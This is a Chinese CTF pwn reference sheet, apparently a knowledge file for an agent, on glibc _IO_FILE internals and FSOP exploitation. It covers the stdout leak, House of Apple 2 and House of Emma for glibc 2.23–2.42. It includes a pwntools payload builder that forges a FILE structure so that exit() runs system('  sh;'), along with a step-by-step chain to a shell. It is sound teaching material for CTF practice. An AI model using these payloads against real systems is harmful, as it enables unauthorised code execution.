---
title: CTF Pwn - IO_FILE 结构与 FSOP 利用
categories:
  - pwn
topics:
  - _IO_FILE
  - vtable
  - FSOP
  - house of apple 2
  - house of emma
  - stdout leak
  - _IO_list_all
  - wide data
signals:
  - 堆题但只有一次任意写
  - 能改 stdout/stderr 结构体
  - 程序退出或 fflush 时触发
  - glibc 2.35+ 无 __free_hook
  - 需要 exit 链而非栈迁移
load_when: 题目给出 malloc/free 菜单、能改写 libc 中 stdout/stderr 的字段，或 glibc ≥ 2.34 且常规 hook 已被移除时，用来规划 stdout 泄露与 FSOP 退出链。
---

# CTF Pwn - IO_FILE 结构与 FSOP 利用

> **适用版本**: glibc 2.23 – 2.42（重点覆盖 2.31 / 2.35 / 2.39 / 2.42）
> **最后更新**: 2026-11-29
> **覆盖**: `_IO_FILE` 布局、vtable 校验、stdout 泄露、`_IO_flush_all_lockp` 触发链、House of Apple 2、House of Emma、`_IO_list_all` 与宽字符数据路线
> **参考**: how2heap、House of Apple 2 系列博客、glibc libio 源码

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 菜单题里有 `malloc/free/edit/show`，但漏洞只够一次任意写或一次 largebin attack，没有栈溢出。
- glibc 版本 ≥ 2.34：`__free_hook` / `__malloc_hook` 已被移除，靠 hook 的套路失效。
- 题目在 `main` 返回前调用 `exit()`，或代码里有 `fflush(stdout)`、`puts`、`printf` 刷新行为。
- 能泄露 libc 基址，且能写到 `_IO_2_1_stdout_` 或可控堆块（伪造 FILE）。

### 5 分钟检查清单

```bash
# 1. 看 libc 版本与符号
strings ./libc.so.6 | grep -m1 "GNU C Library"
readelf -sW ./libc.so.6 | grep -E "_IO_2_1_stdout_|_IO_list_all|_IO_wfile_jumps"

# 2. 看程序退出路径
objdump -d ./chall | grep -E "exit@plt|_exit|fflush|puts@plt"

# 3. 看题目给了几次写、写哪里
#    edit 下标是否越界、能否写到 chunk 之外的 libc 指针
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 只有一次任意写，但能写 libc 中 stdout | 先做 stdout 泄露，再打 FSOP |
| 能写堆上伪造的 FILE，但写不到 libc | 用 `_IO_list_all` 挂 fake FILE，或 Apple 2 的 wide-data 路线 |
| 程序无输出、直接退出 | 走 `exit()` → `_IO_cleanup` → `_IO_flush_all_lockp` |
| glibc 2.35+ 且无栈溢出 | 放弃 hook，转向 `_IO_wfile_jumps` / `setcontext` |
| 只能改 8 字节 | 优先改 vtable 指针到 libc 段内合法表，或改 `_wide_data` 指针 |

## 核心知识点

### 1. `_IO_FILE` 在 x86-64 下的关键偏移

`struct _IO_FILE` 大小 0xd8，`_IO_FILE_plus` 在其后追加 vtable 指针（0xd8）。常用字段：

| 偏移 | 字段 | 用途 |
| --- | --- | --- |
| 0x00 | `_flags` | 低 32 位；`0xfbad0000` 为 magic，`0x8` = `_IO_NO_WRITES`，`0x800` = `_IO_CURRENTLY_PUTTING`，`0x1000` = `_IO_IS_APPENDING` |
| 0x08 | `_IO_read_ptr` | 读指针 |
| 0x10 | `_IO_read_end` | 读结束 |
| 0x18 | `_IO_read_base` | 读缓冲起点 |
| 0x20 | `_IO_write_base` | 写缓冲起点，stdout 泄露的关键 |
| 0x28 | `_IO_write_ptr` | 写指针，决定泄露长度 |
| 0x30 | `_IO_write_end` | 写结束 |
| 0x38 | `_IO_buf_base` | 缓冲区起点 |
| 0x40 | `_IO_buf_end` | 缓冲区终点 |
| 0x68 | `_chain` | 下一个 FILE，`_IO_list_all` 链表 |
| 0x70 | `_fileno` | 文件描述符 |
| 0x88 | `_lock` | 锁指针 |
| 0x90 | `_offset` | 文件偏移 |
| 0x98 | `_codecvt` | 编码转换 |
| 0xa0 | `_wide_data` | 宽字符数据指针，Apple 2 的核心 |
| 0xc0 | `_mode` | 模式，`_IO_flush_all_lockp` 要求 ≤ 0 |
| 0xd8 | `vtable` | `_IO_jump_t` 指针，2.24+ 受校验 |

### 2. vtable 校验（glibc 2.24+）

```c
/* libio/vtables.c */
static inline void IO_validate_vtable (const struct _IO_jump_t *vtable) {
  uintptr_t section_length = __stop___libc_IO_vtables - __start___libc_IO_vtables;
  uintptr_t offset = (uintptr_t) vtable - (uintptr_t) __start___libc_IO_vtables;
  if (__glibc_unlikely (offset >= section_length))
    _IO_vtable_check ();   /* 通常直接 abort */
}
```

结论：

- 伪造 vtable 必须落在 libc 的 `__libc_IO_vtables` 段内，或利用段内已有表的字段（例如改 `_wide_data->_wide_vtable`，它不受 `IO_validate_vtable` 检查）。
- 2.24 之前可直接把 vtable 指向堆；2.24 之后这条路彻底关闭，这就是 House of Orange 在 2.24+ 需要改造的原因。
- 覆盖 vtable 的最低成本：把 FILE 的 vtable 改成 `_IO_wfile_jumps`（libc 段内），再用 `_wide_data` 做二级跳转。

### 3. stdout 泄露

目标：让 `puts` / `printf` / `fflush` 把 libc 内存当字符串输出。

典型布置（以 `_IO_2_1_stdout_` 为例）：

```text
_flags        = 0xfbad1800   # magic + _IO_CURRENTLY_PUTTING|_IO_IS_APPENDING
_IO_write_base = 0           # 从 libc 基址开始泄露
_IO_write_ptr  = 0x100       # 泄露长度
_IO_write_end  = 0x100
_IO_buf_base   = 0
_IO_buf_end    = 0
```

实战中不要死记一份字段：不同发行版补丁会在 flush 路径上增加判断，先用本地同版本 libc 跑通，再上远程。泄露后用 `libc.sym['_IO_2_1_stdout_']` 反推基址。

### 4. `_IO_flush_all_lockp` 触发链

`exit()` → `__run_exit_handlers` → `_IO_cleanup` → `_IO_flush_all_lockp`，遍历 `_IO_list_all` 链表：

```c
if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
     || (_IO_vtable_offset (fp) == 0
         && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base)))
    && _IO_OVERFLOW (fp, EOF) == EOF)
```

两个分支对应两条路线：

- 普通字节流：`_mode <= 0` 且 `_IO_write_ptr > _IO_write_base`，走 `vtable->__overflow`。
- 宽字符流：`_mode > 0` 且 `_wide_data->_IO_write_ptr > _wide_data->_IO_write_base`，走 `_IO_wfile_jumps` 系列。

### 5. House of Apple 2（glibc 2.35 / 2.39 主力）

思路：把 vtable 改成 `_IO_wfile_jumps`，让 flush 进入 `_IO_wfile_overflow`，再进入 `_IO_wdoallocbuf`，最终调用 `_wide_data->_wide_vtable->__doallocate(fp)`。把 `__doallocate` 填成 `system`，`fp` 开头放命令字符串，即 `system(fp)`。

约束（按 2.35/2.39 源码）：

```text
_flags                     = 0        # 或 "  sh;" 这类不置位 _IO_NO_WRITES 的值
_IO_write_ptr              > _IO_write_base     # 例如 1 > 0
_wide_data->_IO_write_base = 0
_wide_data->_IO_write_ptr  = 1
_wide_data->_IO_buf_base   = 0        # 保证 _IO_wdoallocbuf 走 __doallocate
_wide_data->_wide_vtable   = fake_vtable（堆上可控）
fake_vtable->__doallocate  = system / one_gadget
vtable                     = _IO_wfile_jumps （libc 段内合法）
fp 首 8 字节                = "  sh;"（system 参数）
```

落地要点：

- `_wide_data` 可以指向堆上伪造块，`_wide_vtable` 也放堆上，避开 vtable 校验。
- 触发点选 `exit()` 最稳；若程序只调用 `fflush(stdout)`，把 fake FILE 挂到 `_IO_list_all` 或直接覆盖 stdout 本身。
- glibc 2.39 上该链仍可用，但要注意 `_IO_wfile_overflow` 对 `_flags` 的判断，建议以 how2heap 对应版本文件为准。

### 6. House of Emma

与 Apple 2 共用“宽字符 vtable 二级跳转”思路，区别是触发路径换成读操作：`fread`/`fgets` 假 stdin 时进入 `_IO_wfile_underflow`，内部同样会走到 `_IO_wdoallocbuf` → `_IO_WDOALLOCATE(fp)`。

适用场景：

- 程序退出前没有 flush，但会读输入（`scanf`、`read`、`fgets`）。
- 只需要控制 `_wide_data` 与 `_wide_vtable`，对 `_flags` 的写约束比 Apple 2 少，但通常需要配合一次 `fread` 调用。

### 7. `_IO_list_all` 与 fake FILE 链

当能写 `_IO_list_all`（libc 全局变量）时：

```text
_IO_list_all = fake_FILE
fake_FILE._chain = 0
fake_FILE.vtable = 段内合法表（_IO_wfile_jumps 或 _IO_str_jumps 等）
```

退出时遍历到 fake FILE，按 `_mode` 走对应 overflow。注意 2.24+ 的 vtable 校验，`_IO_str_jumps` 的参数是整数（尺寸），更适合配 one_gadget 而不是 `system`。

### 8. 版本差异速查

| glibc | 关键变化 | 对 FSOP 的影响 |
| --- | --- | --- |
| ≤ 2.23 | 无 vtable 校验，`__free_hook` 存在 | House of Orange 直接打 `_IO_list_all` |
| 2.24 | 增加 `IO_validate_vtable` | vtable 必须指向 libc 段内 |
| 2.27 | tcache 引入 | 堆布局更容易，FSOP 常配 tcache poisoning |
| 2.31 | 常见比赛版本 | Apple 2 / Emma / stdout 泄露均可用 |
| 2.34 | 删除 `__free_hook`、`__malloc_hook` | FSOP 成为主退出链 |
| 2.35 | `_IO_wfile_jumps` 路线稳定 | Apple 2 主流化 |
| 2.39 | 宽字符链仍可用 | 注意 `_flags` 与 `_mode` 细节 |
| 2.42 | tcache 大块可 opt-in（最大 4 MiB）、64 小 bin + 12 大 bin | 不影响 FSOP，但改变堆布局 |

## 攻击链与解题流程

### Step 1：确认漏洞原语

- 一次任意写：优先写 `_IO_2_1_stdout_` 做泄露，再写 `_IO_list_all` 或 stdout 做 FSOP。
- 一次 UAF：把 freed chunk 改造成 fake FILE 或 fake `_wide_data`，挂到 `_IO_list_all`。
- largebin attack：把堆地址写到 `_IO_list_all`，再在堆上布置 fake FILE。

### Step 2：泄露 libc 与堆

- 用 stdout 泄露拿 libc 基址。
- 如果只能泄露堆地址，先算 `_IO_2_1_stdout_` 与堆的相对关系（同版本 libc 固定），或先做一次 unsorted bin 泄露。

### Step 3：布置 fake FILE / wide_data

推荐布局（堆上连续块）：

```text
[ fake_FILE (0xe0) ][ fake_wide_data (0x100) ][ fake_vtable (0x40) ][ "  sh;" 字符串 ]
```

字段按第 5 节填写；`vtable = libc + _IO_wfile_jumps`。

### Step 4：挂链并触发

- 写 `_IO_list_all = fake_FILE`（或直接覆盖 `_IO_2_1_stdout_`）。
- 让程序正常 `exit()`；如果程序用 `_exit()`，需要找 `fflush`、`fclose`、`abort` 等其他触发点。
- 观察是否执行 `system("  sh;")`；失败时用 gdb 在 `_IO_wfile_overflow`、`_IO_wdoallocbuf` 下断点核对分支。

### Step 5：拿 shell 后的收尾

- 远程无交互时改用 `system("cat /flag")` 或 `execve("/bin/sh",0,0)` + `cat` 管道。
- 若 seccomp 禁止 `execve`，改用 ORW 的 ROP，不要走 FSOP。

## 常见变体与绕过

- **只能写 2 字节**：改 stdout 的 `_flags` 低 2 字节做泄露，再改 `_wide_data` 指针低位。
- **`_IO_list_all` 不可写**：直接覆盖 `_IO_2_1_stdout_`，让下一次 `puts` 触发 flush；或用 `stderr`。
- **程序不退出**：寻找 `fflush(NULL)`、`fclose`、`setbuf`、`abort` 的调用点；`fclose` 会走 `_IO_FINISH`，需要另一张表。
- **vtable 校验挡住**：不要伪造 vtable 本体，改成“改 `_wide_data` 指针 + 段内 `_IO_wfile_jumps`”的二级跳转。
- **`_flags` 置位导致提前返回**：把 `_flags` 清零后，再单独构造命令字符串；必要时把命令放在 `fp + 8` 并把 `fp` 首 qword 设为合法低 flags。
- **glibc 2.39+ 新增检查**：以目标 libc 反汇编为准，逐条对照 `_IO_wfile_overflow` 的分支。

## 工具与脚本模板

### 计算偏移与表地址

```python
from pwn import *
libc = ELF("./libc.so.6", checksec=False)
stdout = libc.sym["_IO_2_1_stdout_"]
wfile_jumps = libc.sym["_IO_wfile_jumps"]
list_all = libc.sym["_IO_list_all"]
system = libc.sym["system"]
print(hex(stdout), hex(wfile_jumps), hex(list_all))
```

### House of Apple 2 布局（pwntools 伪代码）

```python
def build_apple2(heap_addr, cmd=b"  sh;"):
    fake_file = heap_addr
    wide_data = fake_file + 0xe0
    wide_vtable = wide_data + 0x100
    payload = flat({
        0x00: cmd.ljust(8, b"\x00"),      # system 的参数，同时充当 _flags
        0x20: 0,                           # _IO_write_base
        0x28: 1,                           # _IO_write_ptr
        0x38: 0,                           # _IO_buf_base
        0x68: 0,                           # _chain
        0xa0: wide_data,                   # _wide_data
        0xc0: 0,                           # _mode
        0xd8: wfile_jumps,                 # vtable
    }, length=0xe0)
    wide = flat({
        0x00: 0, 0x08: 1,                  # _IO_write_base / _IO_write_ptr
        0x18: 0,                           # _IO_buf_base
        0xe0: wide_vtable,                 # _wide_vtable
    }, length=0x100)
    vt = flat({0x18: system}, length=0x40) # __doallocate 的槽位按目标 libc 核对
    return payload + wide + vt
```

> 上表的 `0x18` 只是示例槽位，实际以 `struct _IO_jump_t` 的 `__doallocate` 偏移为准，先 `pahole`/反汇编确认。

### gdb 断点

```gdb
set pagination off
b _IO_flush_all_lockp
b _IO_wfile_overflow
b _IO_wdoallocbuf
run
# 命中后检查
p/x *(struct _IO_FILE_plus*)$rdi
p/x *(struct _IO_wide_data*)$rdi-> _wide_data
```

### 常用检查

```bash
checksec ./chall
one_gadget ./libc.so.6
ROPgadget --binary ./libc.so.6 | grep "leave ; ret"
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 忘记 vtable 校验 | 程序 `Fatal error: glibc detected an invalid stdio handle` | vtable 改为 libc 段内表 |
| `_flags` 置了 `_IO_NO_WRITES` | flush 时直接返回 EOF，不执行链 | `_flags` 清零或确保低 4 位不置位 |
| `_wide_data` 指向不可写内存 | `SIGSEGV` 在 `_IO_wdoallocbuf` | fake wide_data 必须在堆上且可写 |
| `__doallocate` 槽位偏移错 | 调用到别的函数或崩溃 | 用 `pahole` 或 gdb `ptype` 确认 |
| 用 `_exit` 结束 | 完全不触发 flush | 换触发点或改 exit 路径 |
| stdout 泄露长度过大 | 触发 `SIGSEGV` 或输出截断 | 限制 `_IO_write_ptr` 到可读范围 |
| 远程 libc 与本地不同 | 本地通、远程崩 | 用 libc-database / libc.rip 精确匹配 |

验证顺序：本地同版本 libc → 本地 ASLR 开 → 远程。每次失败都在 `_IO_flush_all_lockp`、`_IO_wfile_overflow`、`_IO_wdoallocbuf` 三处下断，确认走到哪一步。

## 进阶方向

- `_IO_cookie_jumps` / `_IO_cookie_file`：通过 `fopen` 的 cookie 机制做函数指针调用，适合有 `fopen` 可控路径的题。
- `setcontext` + 堆上 SROP：glibc 2.29+ 的 `setcontext+61` 仍可用，适合有 `rdi` 控制但没有 FSOP 写原语的题。
- `_IO_wfile_underflow_mmap`、`_IO_wstrn_jumps` 等冷门表：在 Apple 2 被补丁挡住时作为替代。
- `exit_funcs` / `_rtld_global` 路线：需要写 ld.so 数据，2.34+ 有指针保护，比赛出现频率低。
- 结合 `tcache stashing unlink` 把 fake FILE 精确分配到 libc 附近，减少堆地址泄露需求。

## 参考来源

- [基于 house-of-apple2 的 GLIBC2.39 利用](https://blogyoulin.top/2024/05/30/house-of-apple2-GLIBC2-39/) — 访问于 2026-11-29
- [FSOP 分享 - House of summ2r](https://summ2.link/categories/CTF/vidarshare-fsop/) — 访问于 2026-11-29
- [glibc libio/vtables.c](https://sourceware.org/git/?p=glibc.git;a=blob;f=libio/vtables.c) — 访问于 2026-11-29
- [glibc libio/wfileops.c](https://sourceware.org/git/?p=glibc.git;a=blob;f=libio/wfileops.c) — 访问于 2026-11-29
- [how2heap 仓库](https://github.com/shellphish/how2heap) — 访问于 2026-11-29
- [glibc 2.42 release announcement](https://sourceware.org/pipermail/libc-announce/2025/000048.html) — 访问于 2026-11-29
- [libc.rip - libc 数据库](https://libc.rip/) — 访问于 2026-11-29
